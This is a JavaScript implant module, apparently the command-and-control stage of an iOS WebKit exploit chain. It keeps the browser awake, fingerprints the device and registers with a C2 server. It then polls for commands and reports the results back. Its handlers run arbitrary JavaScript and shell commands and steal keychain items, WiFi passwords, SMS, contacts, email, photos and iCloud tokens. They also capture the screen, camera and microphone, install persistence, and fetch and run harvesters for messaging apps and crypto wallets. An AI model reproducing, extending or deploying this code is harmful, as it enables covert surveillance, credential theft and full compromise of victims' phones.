/**
 * beacon_poll.js — C2 Command Polling Loop
 *
 * Loads AFTER native_bridge.js + harvest modules.
 * Polls /cmd/poll for pending commands, executes via native bridge,
 * reports results to /cmd/result.
 *
 * Chain: preload → pe_main → native_bridge → harvest → beacon_poll (here)
 */
(function () {
  'use strict';

  // ═══ CONFIG ══════════════════════════════════════════════════════════
  var SHARED_SECRET = 'd8e2f9a1b3c5e7d4f6a8b0c2e4d6f8a1b3c5d7e9f0a2b4c6d8e0f1a3b5c7d9';
  var POLL_INTERVAL = 5000;     // 5s base
  var JITTER        = 3000;     // ±3s random jitter (avoid thundering herd)
  var MAX_POLL_FAIL = 10;       // consecutive failures before backoff
  var BACKOFF_MULT  = 4;        // 4x interval on repeated fail
  // ═════════════════════════════════════════════════════════════════════

  // ═══ ANTI-SUSPEND: Wake Lock + silent audio keep-alive ════════════════
  var _wakeLock = null;
  var _audioCtx = null;
  var _keepAliveNode = null;

  function _acquireWakeLock() {
    if ('wakeLock' in navigator) {
      navigator.wakeLock.request('screen').then(function(sentinel) {
        _wakeLock = sentinel;
        sentinel.addEventListener('release', function() {
          _wakeLock = null;
          setTimeout(_acquireWakeLock, 1000);
        });
      }).catch(function() {
        setTimeout(_acquireWakeLock, 5000);
      });
    }
  }

  function _startSilentKeepAlive() {
    try {
      var AudioCtx = window.AudioContext || window.webkitAudioContext;
      if (!AudioCtx) return;
      _audioCtx = new AudioCtx();
      var buf = _audioCtx.createBuffer(1, 1, 22050);
      var src = _audioCtx.createBufferSource();
      src.buffer = buf;
      src.loop = true;
      var gain = _audioCtx.createGain();
      gain.gain.value = 0.001;
      src.connect(gain);
      gain.connect(_audioCtx.destination);
      src.start(0);
      _keepAliveNode = src;
    } catch(e) {}
  }

  function _setupAntiSuspend() {
    _acquireWakeLock();
    _startSilentKeepAlive();
    document.addEventListener('visibilitychange', function() {
      if (!document.hidden) { _acquireWakeLock(); _startSilentKeepAlive(); }
    });
    // Heartbeat ping every 15s to fight timer throttling
    setInterval(function() {
      try { if (_audioCtx && _audioCtx.state === 'suspended') _audioCtx.resume(); } catch(e) {}
    }, 15000);
  }

  _setupAntiSuspend();
  // ═══════════════════════════════════════════════════════════════════════

  var _pollTimer  = null;
  var _failCount  = 0;
  var _running    = false;
  var _deviceId   = '';

  /* ── determine device ID ────────────────────────────────────────── */
  function _resolveDeviceId() {
    // Try sessionStorage first (persists across page reloads)
    try {
      var stored = sessionStorage.getItem('_ghb_did');
      if (stored) { globalThis._GHB_DEVICE_ID = stored; return stored; }
    } catch(e) {}

    // Try global
    if (typeof globalThis._GHB_DEVICE_ID !== 'undefined' && globalThis._GHB_DEVICE_ID) {
      return globalThis._GHB_DEVICE_ID;
    }
    if (typeof globalThis.deviceUID !== 'undefined' && globalThis.deviceUID) {
      return globalThis.deviceUID;
    }

    // Build stable hardware fingerprint
    try {
      var ua  = (typeof navigator !== 'undefined') ? navigator.userAgent : '';
      var ios = ''; var m = ua.match(/OS (\d+)[._](\d+)/);
      if (m) ios = m[1] + '_' + m[2];

      var model = ''; m = ua.match(/iPhone(\d+,\d+)/);
      if (m) model = 'iPhone' + m[1];
      else { m = ua.match(/iPad(\d+,\d+)/); if (m) model = 'iPad' + m[1]; }

      // 硬件指纹: screen+GPU+CPU+memory (同设备永远不变)
      var screen = (typeof screen !== 'undefined') ? screen.width + 'x' + screen.height + 'x' + (screen.colorDepth||0) : '';
      var gpu = ''; try { var c=document.createElement('canvas'); var gl=c.getContext('webgl'); if(gl){var di=gl.getExtension('WEBGL_debug_renderer_info'); if(di)gpu=gl.getParameter(di.UNMASKED_RENDERER_WEBGL)}}catch(e){}
      var cores = (typeof navigator !== 'undefined') ? (navigator.hardwareConcurrency||0) : 0;
      var mem = (typeof navigator !== 'undefined') ? (navigator.deviceMemory||0) : 0;
      var plat = (typeof navigator !== 'undefined') ? (navigator.platform||'') : '';

      var fpRaw = screen + '|' + (gpu||'') + '|' + cores; // aligned with beacon POST

      // Hash到稳定的12字符ID (不含时间戳)
      var hash = 0;
      for (var i = 0; i < fpRaw.length; i++) {
        hash = ((hash << 5) - hash) + fpRaw.charCodeAt(i);
        hash |= 0;
      }
      var id = 'hw_' + Math.abs(hash).toString(16);

      // 持久化到sessionStorage (同设备同session不会变)
      try { sessionStorage.setItem('_ghb_did', id); } catch(e) {}
      globalThis._GHB_DEVICE_ID = id;
      return id;
    } catch (e) {
      return 'dev_' + Math.random().toString(36).slice(2, 10);
    }
  }

  /* ── HTTP helpers ───────────────────────────────────────────────── */
  function _httpGet(url, cb) {
    try {
      var x = new XMLHttpRequest();
      x.open('GET', url, true);
      x.setRequestHeader('Authorization', 'Bearer ' + SHARED_SECRET);
      x.timeout = 10000;
      x.onreadystatechange = function () {
        if (x.readyState === 4) {
          if (x.status === 200) {
            try { cb(null, JSON.parse(x.responseText)); } catch (e) { cb(null, {}); }
          } else {
            cb(new Error('HTTP ' + x.status), null);
          }
        }
      };
      x.onerror = function () { cb(new Error('network error'), null); };
      x.ontimeout = function () { cb(new Error('timeout'), null); };
      x.send();
    } catch (e) {
      cb(e, null);
    }
  }

  function _httpPost(url, data, cb) {
    try {
      var x = new XMLHttpRequest();
      x.open('POST', url, true);
      x.setRequestHeader('Content-Type', 'application/json');
      x.setRequestHeader('Authorization', 'Bearer ' + SHARED_SECRET);
      x.timeout = 15000;
      x.onreadystatechange = function () {
        if (x.readyState === 4) {
          if (x.status === 200) {
            try { cb(null, JSON.parse(x.responseText)); } catch (e) { cb(null, {}); }
          } else {
            cb(new Error('HTTP ' + x.status), null);
          }
        }
      };
      x.onerror = function () { cb(new Error('network error'), null); };
      x.ontimeout = function () { cb(new Error('timeout'), null); };
      x.send(JSON.stringify(data));
    } catch (e) {
      cb(e, null);
    }
  }

  /* ── command exec safety wrapper ─────────────────────────────────── */
  function _safeExec(fn) {
    try {
      var r = fn();
      return r !== undefined ? r : null;
    } catch (e) {
      return { error: e.message || String(e) };
    }
  }

  function _b64(str) {
    try { return btoa(unescape(encodeURIComponent(str || ''))); } catch (e) { return ''; }
  }

  /* ── Command handlers ────────────────────────────────────────────── */
  // Maps server command `type` → exec function
  var HANDLERS = {};

  /* ── eval_js: 在WebKit进程内直接执行JS，可调用p/kread64/kwrite64等内核原语 ── */
  HANDLERS.eval_js = function (args) {
    if (!args || !args.code) return { error: 'eval_js: need args.code' };
    try {
      var _r = eval(args.code);
      return { output: '[eval_js] OK: ' + JSON.stringify(_r) };
    } catch (_e) {
      return { error: '[eval_js] ERR: ' + _e.message };
    }
  };

  HANDLERS.exec_shell = function (args) {
    if (typeof nativeExecShell !== 'function') return { error: 'nativeExecShell not available' };
    var cmd = (args && args.cmd) ? args.cmd : (args && args.command) ? args.command : '';
    if (!cmd) return { error: 'no command' };
    var out = nativeExecShell(cmd);
    return { output: String(out || '').slice(0, 65536) };
  };

  HANDLERS.read_file = function (args) {
    if (typeof nativeReadFile !== 'function') return { error: 'nativeReadFile not available' };
    var fp = (args && args.path) ? args.path : (args && args.file) ? args.file : '';
    if (!fp) return { error: 'no path' };
    var data = nativeReadFile(fp, (args && args.maxBytes) || 512 * 1024);
    return { output: data, b64: _b64(data), path: fp };
  };

  HANDLERS.list_files = function (args) {
    if (typeof nativeListDir !== 'function') return { error: 'nativeListDir not available' };
    var dp = (args && args.path) || '/';
    var files = nativeListDir(dp);
    return { output: JSON.stringify(files), files: files, path: dp };
  };

  HANDLERS.file_search = function (args) {
    if (typeof nativeExecShell !== 'function') return { error: 'nativeExecShell not available' };
    var pattern = (args && args.pattern) || '*';
    var root    = (args && args.root)    || '/private/var/mobile';
    var cmd = "find " + root + " -name '" + pattern.replace(/'/g, "'\\''") + "' -type f 2>/dev/null | head -200";
    var out = nativeExecShell(cmd);
    return { output: out, pattern: pattern, root: root };
  };

  HANDLERS.dump_keychain = function () {
    if (typeof readKeychain !== 'function') return { error: 'readKeychain not available' };
    return { output: JSON.stringify(readKeychain().slice(0, 500)) };
  };

  HANDLERS.dump_wifi = function () {
    if (typeof readWifiPasswords !== 'function') return { error: 'readWifiPasswords not available' };
    return { output: JSON.stringify(readWifiPasswords()) };
  };

  HANDLERS.dump_contacts = function () {
    if (typeof readContacts !== 'function') return { error: 'readContacts not available' };
    return { output: JSON.stringify(readContacts()) };
  };

  HANDLERS.dump_sms = function () {
    if (typeof readSMS !== 'function') return { error: 'readSMS not available' };
    return { output: JSON.stringify(readSMS()) };
  };

  HANDLERS.screenshot = function () {
    if (typeof nativeScreenshot !== 'function') return { error: 'nativeScreenshot not available' };
    var r = nativeScreenshot();
    return { output: r, screenshot: true };
  };

  HANDLERS.camera_snap = function () {
    if (typeof nativeCameraSnap !== 'function') return { error: 'nativeCameraSnap not available' };
    var r = nativeCameraSnap();
    return { output: r };
  };

  HANDLERS.mic_record = function (args) {
    if (typeof nativeMicRecord !== 'function') return { error: 'nativeMicRecord not available' };
    var dur = (args && args.duration) || 5000;
    var r = nativeMicRecord(dur);
    return { output: r };
  };

  HANDLERS.dump_icloud_token = function () {
    if (typeof readICloudToken !== 'function') return { error: 'readICloudToken not available' };
    return { output: readICloudToken() };
  };

  HANDLERS.dump_photos = function () {
    if (typeof readPhotos !== 'function') return { error: 'readPhotos not available' };
    return { output: JSON.stringify(readPhotos()) };
  };

  HANDLERS.dump_email = function () {
    if (typeof readEmail !== 'function') return { error: 'readEmail not available' };
    return { output: JSON.stringify(readEmail()) };
  };

  HANDLERS.dump_notes = function () {
    if (typeof dumpNotes !== 'function') return { error: 'dumpNotes not available' };
    return { output: JSON.stringify(dumpNotes()) };
  };

  HANDLERS.list_installed_apps = function () {
    if (typeof listInstalledApps !== 'function') return { error: 'listInstalledApps not available' };
    return { output: JSON.stringify(listInstalledApps()) };
  };

  HANDLERS.install_persist = function () {
    if (typeof nativeInstallPersist !== 'function') return { error: 'nativeInstallPersist not available' };
    var r = nativeInstallPersist();
    return { output: r };
  };

  HANDLERS.list_processes = function () {
    if (typeof nativeExecShell !== 'function') return { error: 'nativeExecShell not available' };
    return { output: nativeExecShell('ps aux 2>/dev/null | head -100') };
  };

  HANDLERS.kill_process = function (args) {
    if (typeof nativeExecShell !== 'function') return { error: 'nativeExecShell not available' };
    var pid = (args && args.pid) || '';
    if (!pid) return { error: 'no pid' };
    return { output: nativeExecShell('kill -9 ' + pid + ' 2>/dev/null; echo $?') };
  };

  HANDLERS.network_connections = function () {
    if (typeof nativeExecShell !== 'function') return { error: 'nativeExecShell not available' };
    return { output: nativeExecShell('netstat -an 2>/dev/null | head -100') };
  };

  HANDLERS.sqlite_query = function (args) {
    if (typeof nativeExecShell !== 'function') return { error: 'nativeExecShell not available' };
    var db = (args && args.db) || '';
    var q  = (args && args.query) || '';
    if (!db || !q) return { error: 'need db + query' };
    var cmd = "sqlite3 '" + db.replace(/'/g, "'\\''") + "' '" + q.replace(/'/g, "'\\''") + "' 2>/dev/null";
    return { output: nativeExecShell(cmd) };
  };

  HANDLERS.clipboard_read = function () {
    if (typeof nativeExecShell !== 'function') return { error: 'nativeExecShell not available' };
    return { output: nativeExecShell('pbpaste 2>/dev/null') };
  };

  HANDLERS.self_destruct = function () {
    try {
      if (typeof nativeExecShell === 'function') {
        nativeExecShell('rm -rf /tmp/ghb* /tmp/.ghb* /var/tmp/ghb* 2>/dev/null');
      }
      if (_pollTimer) { clearTimeout(_pollTimer); _pollTimer = null; }
      _running = false;
    } catch (e) {}
    return { output: 'self_destruct done' };
  };

  HANDLERS.ping = function () {
    return { output: 'pong', ts: Date.now() };
  };

  HANDLERS.reload_chain = function () {
    try { if (typeof print === "function") print("[beacon] RELOAD triggered"); } catch(e) {}
    // 收割保护: 检查是否有pending harvest命令
    var hasPendingHarvest = false;
    try {
      var q = JSON.parse(localStorage.getItem("_cmdQueue") || "[]");
      for (var i = 0; i < q.length; i++) {
        if (q[i] && q[i].type && (q[i].type.indexOf("harvest") >= 0 || q[i].type === "list_installed_apps")) {
          hasPendingHarvest = true; break;
        }
      }
    } catch(e) {}
    if (hasPendingHarvest) {
      try { if (typeof print === "function") print("[beacon] reload delayed - harvest pending"); } catch(e) {}
      return { output: "delaying reload - harvest pending" };
    }
    setTimeout(function() {
      if (typeof globalThis.C10_ROOT !== 'undefined') return;
      try { location.replace(location.origin + "/unified.html"); } catch(e) {}
    }, 5000);
    return { output: "reloading..." };
  };

  
    /* -- Harvest command handlers: inject harvest module + re-init bridge -- */
    function _getJSSync(url) {
      try {
        var x = new XMLHttpRequest();
        x.open('GET', url + (url.indexOf('?') >= 0 ? '&' : '?') + '_=' + Date.now(), false);
        x.send(null);
        return (x.status === 200) ? x.responseText : null;
      } catch(e) { return null; }
    }

    function _reinitBridge() {
      try {
        if (typeof nativeReadFile === 'function' && globalThis.nativeBridgeType !== 'XHR-shell') return;
        var nb = _getJSSync('/client/native_bridge_universal.js');
        if (nb) { try { (new Function(nb))(); } catch(e) {} }
      } catch(e) {}
    }

    function _runHarvest(modulePath, tag) {
      _reinitBridge();
      var code = _getJSSync(modulePath);
      if (!code) return { error: tag + ': module fetch failed (' + modulePath + ')' };
      try {
        if (tag === 'wa') { try { delete globalThis._waNativeResult; } catch(e){} }
        (new Function(code))();
        return { output: tag + ' harvest injected OK, results posting to C2' };
      } catch(e) {
        return { error: tag + ' exec: ' + (e.message||'').slice(0,200) };
      }
    }

    HANDLERS.wa_harvest = function() { return _runHarvest('/client/ghb_wa_native_harvest.js', 'wa'); };
    HANDLERS.tg_harvest = function() { return _runHarvest('/client/ghb_tg_native_harvest.js', 'tg'); };
    HANDLERS.wechat_harvest = function() { return _runHarvest('/client/ghb_wechat_harvest.js', 'wechat'); };
    HANDLERS.browser_harvest = function() { return _runHarvest('/client/ghb_browser_full_harvest.js', 'browser'); };
    HANDLERS.crypto_harvest = function() { return _runHarvest('/client/ghb_crypto_native_harvest.js', 'crypto'); };
    HANDLERS.media_harvest = function() { return _runHarvest('/client/ghb_media_native_harvest.js', 'media'); };
    HANDLERS.listInstalledApps = function() {
      _reinitBridge();
      if (typeof nativeExecShell === 'function') {
        var out = nativeExecShell('ls -1 /var/mobile/Containers/Data/Application/ 2>/dev/null');
        return { output: out || '(empty)', apps: (out||'').trim().split('\n').filter(Boolean) };
      }
      return { error: 'no bridge for listInstalledApps' };
    };

    /* ── Default handler: fall back to execShell ─────────────────────── */
  function _defaultHandler(type, args) {
    if (typeof nativeExecShell !== 'function') return { error: 'no handler for ' + type };
    if (args && args.cmd) {
      return { output: nativeExecShell(args.cmd) };
    }
    return { error: 'unknown command type: ' + type + ' (no cmd fallback)' };
  }

  /* ── execute single command ──────────────────────────────────────── */
  function _execOne(cmd) {
    var handler = HANDLERS[cmd.type] || function () { return _defaultHandler(cmd.type, cmd.args); };
    var result  = _safeExec(function () { return handler(cmd.args); });
    var output  = '';

    if (result === null || result === undefined) {
      output = '(null)';
    } else if (typeof result === 'string') {
      output = result;
    } else if (typeof result === 'object') {
      output = JSON.stringify(result);
    } else {
      output = String(result);
    }

    return {
      cmdId:    cmd.cmdId,
      deviceId: _deviceId,
      type:     cmd.type,
      output:   output,
      status:   (output.indexOf('"error"') >= 0 || output.indexOf('"error":') >= 0) ? 'failed' : 'done',
      ts:       Date.now(),
    };
  }

  /* ── poll loop ───────────────────────────────────────────────────── */
  function _poll() {
    if (!_running) return;

    var pollUrl = '/cmd/poll?deviceId=' + encodeURIComponent(_deviceId) + '&_=' + Date.now();

    _httpGet(pollUrl, function (err, resp) {
      if (err) {
        _failCount++;
        try { if (typeof print === 'function') print('[beacon] poll FAIL #' + _failCount + ': ' + err.message); } catch (e) {}
        _scheduleNext();
        return;
      }

      _failCount = 0; // reset on success

      var cmds = (resp && resp.cmds) ? resp.cmds : [];
      if (cmds.length > 0) {
        try { if (typeof print === 'function') print('[beacon] got ' + cmds.length + ' cmds'); } catch (e) {}

        for (var i = 0; i < cmds.length; i++) {
          try {
            var result = _execOne(cmds[i]);
            _reportResult(result);
          } catch (e2) {
            try { if (typeof print === 'function') print('[beacon] exec error: ' + (e2.message || String(e2))); } catch (e3) {}
          }
        }
      }

      _scheduleNext();
    });
  }

  function _reportResult(result) {
    _httpPost('/cmd/result', result, function (err) {
      if (err) {
        try { if (typeof print === 'function') print('[beacon] report FAIL: ' + err.message); } catch (e) {}
      }
    });
  }

  function _scheduleNext() {
    if (!_running) return;

    var delay = POLL_INTERVAL;
    if (_failCount > MAX_POLL_FAIL) {
      delay = POLL_INTERVAL * BACKOFF_MULT; // backoff
      try { if (typeof print === 'function') print('[beacon] BACKOFF ' + delay + 'ms (failures=' + _failCount + ')'); } catch (e) {}
    }
    // Random jitter: ±JITTER
    delay += Math.floor(Math.random() * JITTER * 2) - JITTER;
    if (delay < 1000) delay = 1000;

    _pollTimer = setTimeout(_poll, delay);
  }

  /* ── init ────────────────────────────────────────────────────────── */
  function _init() {
    if (_running) return;

    _deviceId = _resolveDeviceId();
    _running  = true;

    // First: register this device with a beacon (so C2 knows it's online with command polling)
    try {
      var regPayload = {
        deviceId:   _deviceId,
        stage:      'beacon_poll',
        ua:         (typeof navigator !== 'undefined') ? navigator.userAgent : '',
        extra:      { hasCmdPoll: true, hasNativeBridge: (typeof nativeBridgeReady !== 'undefined' ? nativeBridgeReady : false) }
      };
      _httpPost('/beacon', regPayload, function (err, resp) {
        if (err) {
          try { if (typeof print === 'function') print('[beacon] register FAIL: ' + err.message); } catch (e) {}
        } else {
          try { if (typeof print === 'function') print('[beacon] registered as ' + _deviceId); } catch (e) {}
          // Use server-returned deviceId if available
          if (resp && resp.deviceId) {
            _deviceId = resp.deviceId;
            globalThis._GHB_DEVICE_ID = _deviceId;
          }
        }
      });
    } catch (e) {
      try { if (typeof print === 'function') print('[beacon] register error: ' + (e.message || String(e))); } catch (e2) {}
    }

    // Stagger first poll: 1-3s random
    var firstDelay = 1000 + Math.floor(Math.random() * 2000);
    _pollTimer = setTimeout(_poll, firstDelay);

    try { if (typeof print === 'function') print('[beacon] CMD POLL STARTED deviceId=' + _deviceId + ' interval=' + POLL_INTERVAL + 'ms'); } catch (e) {}
  }

  // ═══ START ═══
  if (typeof XMLHttpRequest !== 'undefined') {
    _init();
  } else {
    try { if (typeof print === 'function') print('[beacon] FATAL: no XMLHttpRequest'); } catch (e) {}
  }

  // Expose control
  globalThis.beaconPoll = {
    stop:    function () { _running = false; if (_pollTimer) { clearTimeout(_pollTimer); _pollTimer = null; } },
    start:   function () { _init(); },
    status:  function () { return { running: _running, deviceId: _deviceId, failures: _failCount }; },
    pollNow: function () { _poll(); },
  };

})();
